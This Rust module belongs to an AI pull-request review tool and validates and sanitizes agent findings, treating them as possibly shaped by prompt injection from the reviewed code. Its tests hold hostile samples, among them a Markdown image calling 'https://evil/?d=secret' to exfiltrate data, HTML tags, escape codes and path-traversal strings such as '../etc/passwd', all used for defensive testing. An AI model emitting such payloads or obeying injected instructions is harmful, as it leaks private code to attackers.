//! Agent output parsing and validation.
//!
//! Agent output is untrusted: the agent reads attacker-controlled code and may
//! follow injected instructions. Everything here assumes hostile input. Only
//! well-formed findings that point into the diff become inline comments.

use std::collections::{BTreeMap, HashMap};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::config::truncate_chars;
use crate::diff::FileDiff;

pub const MAX_TITLE_CHARS: usize = 200;
pub const MAX_BODY_CHARS: usize = 4_000;
pub const MAX_SUGGESTION_CHARS: usize = 4_000;
pub const MAX_FIX_EDITS: usize = 8;
pub const MAX_FIX_CHARS: usize = 8_000;
pub const MAX_SUMMARY_CHARS: usize = 4_000;
/// Findings beyond this count are dropped before validation.
pub const MAX_RAW_FINDINGS: usize = 200;

#[derive(
    Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize, Default,
)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Info,
    #[default]
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Info => "info",
            Self::Low => "low",
            Self::Medium => "medium",
            Self::High => "high",
            Self::Critical => "critical",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize, Default)]
#[serde(rename_all = "lowercase")]
pub enum Category {
    Security,
    Bug,
    Regression,
    Performance,
    #[default]
    #[serde(other)]
    Other,
}

impl Category {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Security => "security",
            Self::Bug => "bug",
            Self::Regression => "regression",
            Self::Performance => "performance",
            Self::Other => "other",
        }
    }
}

/// The JSON object that agents must return.
#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct AgentReview {
    #[serde(default)]
    pub summary: String,
    #[serde(default)]
    pub findings: Vec<RawFinding>,
    #[serde(default)]
    pub confidence: Option<Confidence>,
    #[serde(default)]
    pub checks_performed: Vec<String>,
    #[serde(default)]
    pub checks_not_run: Vec<String>,
}

/// Agent estimate of certainty, not a calibrated probability.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct Confidence {
    pub score: u8,
    pub reason: String,
}

impl Confidence {
    fn is_valid(&self) -> bool {
        self.score <= 100 && !self.reason.trim().is_empty()
    }

    fn text(value: Option<Self>) -> String {
        match value.filter(Self::is_valid) {
            Some(c) => {
                let mut reason = sanitize_text(&c.reason);
                truncate_chars(&mut reason, 600);
                format!(
                    "**Confidence:** {}/100 (agent estimate). {}",
                    c.score,
                    reason.trim()
                )
            }
            None => "**Confidence:** Not reported.".into(),
        }
    }
}

/// One replacement of whole lines in the file of a finding.
#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct Edit {
    pub start_line: u32,
    pub end_line: u32,
    #[serde(default)]
    pub replacement: String,
}

/// Renders `edits` to `text` as a diff without context lines. Each edit
/// becomes a `@@ -start,old +start,new @@` header, the removed lines, then the
/// added lines. The removed lines let the apply command detect a changed file.
///
/// Returns `None` when the edits are empty, unordered, overlapping, outside
/// the file, or too large.
pub fn fix_diff(text: &str, edits: &[Edit]) -> Option<String> {
    if edits.is_empty() || edits.len() > MAX_FIX_EDITS {
        return None;
    }
    let lines: Vec<&str> = text.lines().collect();
    let mut out = Vec::new();
    let (mut previous_end, mut shift) = (0usize, 0isize);
    for edit in edits {
        let (start, end) = (edit.start_line as usize, edit.end_line as usize);
        if start <= previous_end || end < start {
            return None;
        }
        let old = lines.get(start - 1..end)?;
        let replacement = strip_control(&edit.replacement);
        let new: Vec<&str> = replacement.lines().collect();
        out.push(format!(
            "@@ -{start},{} +{},{} @@",
            old.len(),
            start.checked_add_signed(shift)?,
            new.len()
        ));
        out.extend(old.iter().map(|line| format!("-{line}")));
        out.extend(new.iter().map(|line| format!("+{line}")));
        shift += new.len() as isize - old.len() as isize;
        previous_end = end;
    }
    let diff = out.join("\n");
    (diff.chars().count() <= MAX_FIX_CHARS).then_some(diff)
}

/// Code generated for lines `start..=end` of `text`: a suggestion when one edit
/// replaces exactly those lines, else a diff from `fix_diff`.
#[derive(Debug, PartialEq, Eq)]
pub enum GeneratedCode {
    Suggestion(String),
    Fix(String),
}

/// Returns `None` when `fix_diff` rejects the edits or they change nothing.
pub fn generated_code(text: &str, edits: &[Edit], start: u32, end: u32) -> Option<GeneratedCode> {
    let diff = fix_diff(text, edits)?;
    let lines: Vec<&str> = text.lines().collect();
    let changes = edits.iter().any(|edit| {
        let old = &lines[edit.start_line as usize - 1..edit.end_line as usize];
        !strip_control(&edit.replacement)
            .lines()
            .eq(old.iter().copied())
    });
    if !changes {
        return None;
    }
    if let [edit] = edits
        && (edit.start_line, edit.end_line) == (start, end)
        && !edit.replacement.trim().is_empty()
        && edit.replacement.chars().count() <= MAX_SUGGESTION_CHARS
    {
        return Some(GeneratedCode::Suggestion(strip_control(&edit.replacement)));
    }
    Some(GeneratedCode::Fix(diff))
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct RawFinding {
    pub path: String,
    #[serde(default)]
    pub start_line: Option<u32>,
    pub line: u32,
    pub severity: Severity,
    #[serde(default)]
    pub category: Category,
    pub title: String,
    #[serde(default)]
    pub body: String,
    #[serde(default)]
    pub suggestion: Option<String>,
    #[serde(default)]
    pub fix: Option<Vec<Edit>>,
    #[serde(default)]
    pub confidence: Option<Confidence>,
}

/// A validated finding, safe to publish.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Finding {
    pub path: String,
    pub start_line: Option<u32>,
    pub line: u32,
    pub severity: Severity,
    pub category: Category,
    pub title: String,
    pub body: String,
    pub suggestion: Option<String>,
    /// Diff from `fix_diff` for a fix that a suggestion cannot hold.
    pub fix: Option<String>,
    /// Stable ID used to skip findings already posted on this pull request.
    pub fingerprint: String,
    /// True when the finding can be an inline comment on the diff.
    pub inline: bool,
}

pub const NO_GAPS_REPORTED: &str = "No additional gaps reported.";

pub struct ValidationOptions<'a> {
    pub min_severity: Severity,
    pub max_inline: usize,
    /// Reads a reviewed file at the head commit. Fixes are rendered against it.
    pub source: &'a dyn Fn(&str) -> Option<String>,
}

#[derive(Debug, Default)]
pub struct Validated {
    pub summary: String,
    /// Sorted by severity, highest first.
    pub findings: Vec<Finding>,
    pub dropped: usize,
    pub confidence: Option<u8>,
}

/// Validates agent findings against the pull request diff.
///
/// `files` holds the reviewed files. A finding on a path outside it is
/// dropped. A finding on a line outside the diff stays as a summary-only
/// finding. Duplicate fingerprints keep the most severe copy.
pub fn validate(
    review: AgentReview,
    files: &HashMap<String, FileDiff>,
    options: &ValidationOptions<'_>,
) -> Validated {
    let mut summary = sanitize_text(&review.summary);
    truncate_chars(&mut summary, MAX_SUMMARY_CHARS);
    summary = format!("#### Summary\n\n{}", bullet_text(&summary));
    append_checks(
        &mut summary,
        "Checks performed (agent report)",
        &review.checks_performed,
        "No check details reported.",
    );
    append_checks(
        &mut summary,
        "Checks not run (agent report)",
        &review.checks_not_run,
        NO_GAPS_REPORTED,
    );
    let confidence = review
        .confidence
        .as_ref()
        .filter(|c| c.is_valid())
        .map(|c| c.score);
    summary.push_str("\n\n#### Confidence\n\n- ");
    summary.push_str(&Confidence::text(review.confidence));
    let mut out = Validated {
        summary,
        confidence,
        ..Default::default()
    };
    let mut by_fingerprint: BTreeMap<String, Finding> = BTreeMap::new();

    let total = review.findings.len();
    for raw in review.findings.into_iter().take(MAX_RAW_FINDINGS) {
        match validate_one(raw, files, options) {
            Some(finding) => {
                let keep = by_fingerprint
                    .get(&finding.fingerprint)
                    .is_none_or(|old| finding.severity > old.severity);
                if keep {
                    by_fingerprint.insert(finding.fingerprint.clone(), finding);
                } else {
                    out.dropped += 1;
                }
            }
            None => out.dropped += 1,
        }
    }
    out.dropped += total.saturating_sub(MAX_RAW_FINDINGS);

    let mut findings: Vec<Finding> = by_fingerprint.into_values().collect();
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.path.cmp(&b.path))
            .then_with(|| a.line.cmp(&b.line))
    });
    let mut inline = 0;
    for finding in &mut findings {
        if finding.inline {
            if inline >= options.max_inline {
                finding.inline = false;
                finding.suggestion = None;
                finding.fix = None;
            } else {
                inline += 1;
            }
        }
    }
    out.findings = findings;
    out
}

fn bullet_text(text: &str) -> String {
    text.lines()
        .filter(|line| !line.trim().is_empty())
        .map(|line| format!("- {}", line.trim().trim_start_matches("- ")))
        .collect::<Vec<_>>()
        .join("\n")
}

fn append_checks(summary: &mut String, title: &str, checks: &[String], empty: &str) {
    summary.push_str(&format!("\n\n#### {title}\n\n"));
    if checks.is_empty() {
        summary.push_str(&format!("- {empty}"));
        return;
    }
    // Bound untrusted lists while keeping the GitHub summary below its size limit.
    let mut bytes = 0;
    for check in checks.iter().take(24) {
        let mut text = sanitize_text(check);
        if text.chars().count() > 600 {
            truncate_chars(&mut text, 600);
            text.push_str(" [truncated]");
        }
        let entry = bullet_text(&text);
        if bytes + entry.len() > 10_000 {
            summary.push_str("- Additional check details omitted.\n");
            return;
        }
        bytes += entry.len();
        summary.push_str(&entry);
        summary.push('\n');
    }
    if checks.len() > 24 {
        summary.push_str("- Additional check details omitted.\n");
    }
}

fn validate_one(
    raw: RawFinding,
    files: &HashMap<String, FileDiff>,
    options: &ValidationOptions<'_>,
) -> Option<Finding> {
    if raw.severity < options.min_severity || raw.line == 0 {
        return None;
    }
    let path = normalize_path(&raw.path)?;
    let diff = files.get(&path)?;

    let mut title = sanitize_text(raw.title.lines().next().unwrap_or_default());
    truncate_chars(&mut title, MAX_TITLE_CHARS);
    if title.trim().is_empty() {
        return None;
    }
    let mut body = sanitize_text(&raw.body);
    truncate_chars(&mut body, MAX_BODY_CHARS);
    body.push_str("\n\n");
    body.push_str(&Confidence::text(raw.confidence));

    let start = raw.start_line.filter(|&s| s > 0 && s < raw.line);
    let inline = diff.is_range_commentable(start.unwrap_or(raw.line), raw.line);
    // Suggestions replace the commented lines, so they need a valid range.
    let suggestion = raw
        .suggestion
        .filter(|s| inline && !s.trim().is_empty() && s.chars().count() <= MAX_SUGGESTION_CHARS)
        .map(|s| strip_control(&s));
    // A fix is applied by a reply to the inline comment.
    let fix = raw
        .fix
        .filter(|_| inline && suggestion.is_none())
        .and_then(|edits| fix_diff(&(options.source)(&path)?, &edits));

    let anchor = diff
        .line(raw.line)
        .map(|l| l.content.trim().to_owned())
        .unwrap_or_else(|| raw.line.to_string());
    let fingerprint = fingerprint(&path, raw.category, &title, &anchor);

    Some(Finding {
        path,
        start_line: if inline { start } else { None },
        line: raw.line,
        severity: raw.severity,
        category: raw.category,
        title,
        body,
        suggestion,
        fix,
        fingerprint,
        inline,
    })
}

/// Rejects absolute paths, `..`, and empty segments. Strips a leading `./`.
pub fn normalize_path(path: &str) -> Option<String> {
    let path = path.trim().trim_start_matches("./");
    if path.is_empty() || path.starts_with('/') || path.contains('\\') {
        return None;
    }
    if path
        .split('/')
        .any(|part| part.is_empty() || part == "." || part == "..")
    {
        return None;
    }
    Some(path.to_owned())
}

/// Hash of the location and meaning of a finding. It uses the line content,
/// not the line number, so it stays stable when earlier lines move.
pub fn fingerprint(path: &str, category: Category, title: &str, anchor: &str) -> String {
    let normalized: String = title
        .to_lowercase()
        .split(|c: char| !c.is_alphanumeric())
        .filter(|w| !w.is_empty())
        .collect::<Vec<_>>()
        .join(" ");
    let mut hasher = Sha256::new();
    for part in [path, category.as_str(), &normalized, anchor] {
        hasher.update(part.as_bytes());
        hasher.update([0]);
    }
    hex::encode(&hasher.finalize()[..16])
}

fn strip_control(text: &str) -> String {
    text.chars()
        .filter(|&c| !c.is_control() || c == '\n' || c == '\t')
        .collect()
}

/// Makes agent prose safe to publish as GitHub Markdown.
///
/// - Breaks HTML tags, comments, and block quotes with a zero-width space.
///   Entities would show as `&lt;` inside code.
/// - Disables Markdown images. GitHub fetches image URLs, so an injected
///   image could leak private code to an attacker server in the URL.
/// - Breaks `@mentions` so the bot cannot ping users or teams.
pub fn sanitize_text(text: &str) -> String {
    let text = strip_control(text);
    let mut out = String::with_capacity(text.len());
    let mut prev: Option<char> = None;
    let mut line_start = true;
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '<' if chars
                .peek()
                .is_none_or(|n| n.is_ascii_alphabetic() || "/!?".contains(*n)) =>
            {
                out.push_str("<\u{200B}")
            }
            '>' if line_start => out.push_str("\u{200B}>"),
            '[' if prev == Some('!') => out.push_str("\\["),
            '@' if !prev.is_some_and(|p| p.is_alphanumeric()) => out.push_str("@\u{200B}"),
            _ => out.push(c),
        }
        line_start = c == '\n'
            || line_start && (c.is_whitespace() || c.is_ascii_digit() || "-*+.)>".contains(c));
        prev = Some(c);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn files() -> HashMap<String, FileDiff> {
        let patch = "@@ -1,2 +1,4 @@\n a\n+b\n+c\n d\n@@ -20,1 +22,1 @@\n-x\n+y";
        HashMap::from([("src/a.rs".to_owned(), FileDiff::parse("src/a.rs", patch))])
    }

    fn raw(path: &str, line: u32, severity: Severity, title: &str) -> RawFinding {
        RawFinding {
            path: path.into(),
            start_line: None,
            line,
            severity,
            category: Category::Bug,
            title: title.into(),
            body: "why".into(),
            suggestion: Some("fixed".into()),
            fix: None,
            confidence: None,
        }
    }

    fn opts() -> ValidationOptions<'static> {
        ValidationOptions {
            min_severity: Severity::Low,
            max_inline: 10,
            source: &|_| Some("one\ntwo\nthree\nfour\n".into()),
        }
    }

    #[test]
    fn generated_code_is_a_suggestion_only_for_the_commented_lines() {
        let text = "a\nb\nc\n";
        let edit = |start_line, end_line, replacement: &str| Edit {
            start_line,
            end_line,
            replacement: replacement.into(),
        };
        let code = |edits: &[Edit]| generated_code(text, edits, 2, 3);
        assert_eq!(
            code(&[edit(2, 3, "x\u{7}\ny")]),
            Some(GeneratedCode::Suggestion("x\ny".into()))
        );
        for (edits, diff) in [
            (vec![edit(2, 2, "x")], "@@ -2,1 +2,1 @@\n-b\n+x"),
            (vec![edit(2, 3, "")], "@@ -2,2 +2,0 @@\n-b\n-c"),
            (
                vec![edit(1, 1, "x"), edit(2, 3, "y")],
                "@@ -1,1 +1,1 @@\n-a\n+x\n@@ -2,2 +2,1 @@\n-b\n-c\n+y",
            ),
        ] {
            assert_eq!(code(&edits), Some(GeneratedCode::Fix(diff.into())));
        }
        for edits in [
            vec![],
            vec![edit(2, 3, "b\nc")],
            vec![edit(0, 1, "x")],
            vec![edit(3, 4, "x")],
        ] {
            assert_eq!(code(&edits), None);
        }
    }

    #[test]
    fn fix_needs_an_inline_finding_without_a_suggestion() {
        let edit = |start_line, end_line, replacement: &str| Edit {
            start_line,
            end_line,
            replacement: replacement.into(),
        };
        let with_fix = |line, suggestion: Option<&str>, edits: Vec<Edit>| RawFinding {
            suggestion: suggestion.map(String::from),
            fix: Some(edits),
            ..raw("src/a.rs", line, Severity::High, &format!("t{line}"))
        };
        let review = AgentReview {
            findings: vec![
                with_fix(2, None, vec![edit(1, 1, "one\nzero"), edit(4, 4, "4\u{7}")]),
                with_fix(3, Some("s"), vec![edit(1, 1, "x")]),
                with_fix(9, None, vec![edit(1, 1, "x")]),
            ],
            ..Default::default()
        };
        let out = validate(review, &files(), &opts());
        let fix = |title: &str| {
            let f = out.findings.iter().find(|f| f.title == title).unwrap();
            f.fix.as_deref()
        };
        assert_eq!(
            fix("t2"),
            Some("@@ -1,1 +1,2 @@\n-one\n+one\n+zero\n@@ -4,1 +5,1 @@\n-four\n+4")
        );
        assert_eq!(fix("t3"), None, "a suggestion wins");
        assert_eq!(fix("t9"), None, "not an inline finding");

        let text = "one\ntwo\n";
        for bad in [
            vec![],
            vec![edit(0, 1, "x")],
            vec![edit(2, 1, "x")],
            vec![edit(2, 3, "x")],
            vec![edit(2, 2, "x"), edit(1, 1, "y")],
            vec![edit(1, 2, "x"), edit(2, 2, "y")],
            vec![edit(1, 1, &"x".repeat(MAX_FIX_CHARS))],
            vec![edit(1, 1, "x"); MAX_FIX_EDITS + 1],
        ] {
            assert!(fix_diff(text, &bad).is_none(), "{bad:?}");
        }
    }

    #[test]
    fn parses_agent_json_leniently() {
        let review: AgentReview = serde_json::from_str(
            r#"{"summary":"s","findings":[{"path":"a","line":3,"severity":"high","category":"style","title":"t"}]}"#,
        )
        .unwrap();
        assert_eq!(review.findings[0].category, Category::Other);
        assert!(
            serde_json::from_str::<AgentReview>(
                r#"{"findings":[{"path":"a","line":1,"severity":"urgent","title":"t"}]}"#
            )
            .is_err()
        );
    }

    #[test]
    fn keeps_inline_findings_and_moves_others_to_summary() {
        let review = AgentReview {
            checks_performed: Vec::new(),
            checks_not_run: Vec::new(),
            confidence: None,
            summary: "ok".into(),
            findings: vec![
                raw("src/a.rs", 2, Severity::High, "inline"),
                raw("src/a.rs", 10, Severity::Medium, "outside diff"),
                raw("src/other.rs", 1, Severity::High, "unknown file"),
                raw("../etc/passwd", 1, Severity::High, "traversal"),
                raw("src/a.rs", 3, Severity::Info, "below threshold"),
            ],
        };
        let out = validate(review, &files(), &opts());
        assert_eq!(out.findings.len(), 2);
        assert_eq!(out.dropped, 3);
        assert!(out.findings[0].inline);
        assert_eq!(out.findings[0].suggestion.as_deref(), Some("fixed"));
        assert!(!out.findings[1].inline);
        assert_eq!(out.findings[1].suggestion, None);
    }

    #[test]
    fn multi_line_range_must_be_in_one_hunk() {
        let mut ok = raw("src/a.rs", 3, Severity::High, "range");
        ok.start_line = Some(1);
        let mut bad = raw("src/a.rs", 22, Severity::High, "split");
        bad.start_line = Some(4);
        let out = validate(
            AgentReview {
                checks_performed: Vec::new(),
                checks_not_run: Vec::new(),
                confidence: None,
                summary: String::new(),
                findings: vec![ok, bad],
            },
            &files(),
            &opts(),
        );
        let ok = out.findings.iter().find(|f| f.title == "range").unwrap();
        assert_eq!((ok.start_line, ok.inline), (Some(1), true));
        let bad = out.findings.iter().find(|f| f.title == "split").unwrap();
        assert_eq!((bad.start_line, bad.inline), (None, false));
    }

    #[test]
    fn dedupes_and_caps_inline() {
        let review = AgentReview {
            checks_performed: Vec::new(),
            checks_not_run: Vec::new(),
            confidence: None,
            summary: String::new(),
            findings: vec![
                raw("src/a.rs", 2, Severity::Low, "Same Bug!"),
                raw("src/a.rs", 2, Severity::High, "same bug"),
                raw("src/a.rs", 3, Severity::Medium, "other"),
            ],
        };
        let out = validate(
            review,
            &files(),
            &ValidationOptions {
                min_severity: Severity::Info,
                max_inline: 1,
                ..opts()
            },
        );
        assert_eq!(out.findings.len(), 2);
        assert_eq!(out.findings[0].severity, Severity::High);
        assert!(out.findings[0].inline);
        assert!(!out.findings[1].inline);
    }

    #[test]
    fn confidence_is_bounded_sanitized_and_kept_in_stored_prose() {
        let mut finding = raw("src/a.rs", 2, Severity::High, "bug");
        finding.confidence = Some(Confidence {
            score: 95,
            reason: "Observed @team <img> ![x](https://example.com)".into(),
        });
        let out = validate(
            AgentReview {
                checks_performed: Vec::new(),
                checks_not_run: Vec::new(),
                summary: "Review complete.".into(),
                confidence: Some(Confidence {
                    score: 72,
                    reason: "Callers checked. Tests not run.".into(),
                }),
                findings: vec![finding],
            },
            &files(),
            &opts(),
        );
        assert!(
            out.summary
                .contains("72/100 (agent estimate). Callers checked.")
        );
        assert_eq!(out.confidence, Some(72));
        let body = &out.findings[0].body;
        assert!(body.contains("95/100"));
        assert!(body.contains("@\u{200B}team <\u{200B}img> !\\[x]"));
        for value in [
            None,
            Some(Confidence {
                score: 101,
                reason: "invalid".into(),
            }),
            Some(Confidence {
                score: 80,
                reason: " ".into(),
            }),
        ] {
            assert_eq!(Confidence::text(value), "**Confidence:** Not reported.");
        }
        for score in [0, 100] {
            assert!(
                Confidence::text(Some(Confidence {
                    score,
                    reason: "evidence".into()
                }))
                .contains(&format!("{score}/100"))
            );
        }
    }

    #[test]
    fn confidence_keeps_the_exact_score_as_text() {
        for score in [0, 84, 100] {
            let text = Confidence::text(Some(Confidence {
                score,
                reason: "Evidence checked.".into(),
            }));
            assert_eq!(
                text,
                format!("**Confidence:** {score}/100 (agent estimate). Evidence checked.")
            );
        }
    }

    #[test]
    fn old_agent_output_does_not_invent_confidence() {
        let review = serde_json::from_str(r#"{"summary":"No issues","findings":[]}"#).unwrap();
        let out = validate(review, &files(), &opts());
        assert!(out.summary.ends_with("**Confidence:** Not reported."));
        assert!(
            serde_json::from_str::<AgentReview>(r#"{"confidence":{"score":-1,"reason":"x"}}"#)
                .is_err()
        );
    }

    #[test]
    fn check_report_is_structured_bounded_and_sanitized() {
        let out = validate(AgentReview {
            summary: "Checked callers.\nChecked tests.".into(),
            checks_performed: vec!["Test-code inspection: src/a.rs. Asserted the boundary case in the test source.".into(), "OSV lookup: failed for @team <img> ![x](https://example.com).".into()],
            checks_not_run: vec!["Unit tests: not run. Repository execution is prohibited.".into()],
            ..Default::default()
        }, &files(), &opts());
        assert!(
            out.summary
                .contains("#### Summary\n\n- Checked callers.\n- Checked tests.")
        );
        assert!(
            out.summary
                .contains("#### Checks performed (agent report)\n\n- Test-code inspection:")
        );
        assert!(
            out.summary
                .contains("#### Checks not run (agent report)\n\n- Unit tests: not run.")
        );
        assert!(out.summary.contains("@\u{200B}team <\u{200B}img> !\\[x]"));
        assert!(!out.summary.contains("tests passed"));
        let long_check = format!(
            "Test-code inspection: {} complete.",
            "specific cases, ".repeat(15)
        );
        let long = validate(
            AgentReview {
                checks_performed: vec![long_check.clone()],
                ..Default::default()
            },
            &files(),
            &opts(),
        );
        assert!(long.summary.contains(&long_check));
        let legacy = validate(AgentReview::default(), &files(), &opts());
        assert!(legacy.summary.contains("No check details reported."));
        let huge = validate(
            AgentReview {
                checks_performed: vec!["界".repeat(1_000); 30],
                ..Default::default()
            },
            &files(),
            &opts(),
        );
        assert!(huge.summary.contains("Additional check details omitted."));
        assert!(huge.summary.len() < 20_000);
    }

    #[test]
    fn fingerprint_ignores_line_moves_and_title_case() {
        let a = fingerprint("p", Category::Bug, "Null deref!", "x.unwrap()");
        let b = fingerprint("p", Category::Bug, "null  DEREF", "x.unwrap()");
        let c = fingerprint("p", Category::Bug, "null deref", "y.unwrap()");
        assert_eq!(a, b);
        assert_ne!(a, c);
    }

    #[test]
    fn sanitizes_markdown_attacks() {
        let out =
            sanitize_text("hi @team ![x](https://evil/?d=secret) <img src=x> a@b.c\u{1b}[31m");
        assert!(out.contains("@\u{200B}team"));
        assert!(out.contains("!\\[x]"));
        assert!(out.contains("<\u{200B}img"));
        assert!(out.contains("a@b.c"));
        assert!(!out.contains('\u{1b}'));
        for tag in ["<a", "</a", "<!--", "<?x", "x <", "[a](x`)<img src=y>`"] {
            let out = sanitize_text(tag);
            assert!(out.contains("<\u{200B}"), "{out}");
        }
    }

    #[test]
    fn sanitized_code_shows_no_entities() {
        assert_eq!(
            sanitize_text("`<slug> apply` if a < b && c -> d"),
            "`<\u{200B}slug> apply` if a < b && c -> d"
        );
        assert_eq!(
            sanitize_text("> a\n - > b\n1. > c > d"),
            "\u{200B}> a\n - \u{200B}> b\n1. \u{200B}> c > d"
        );
    }

    #[test]
    fn normalizes_paths() {
        assert_eq!(normalize_path("./src/a.rs").as_deref(), Some("src/a.rs"));
        for bad in ["/etc/passwd", "a/../b", "a//b", "", "a\\b", "a/./b"] {
            assert_eq!(normalize_path(bad), None, "{bad}");
        }
    }
}
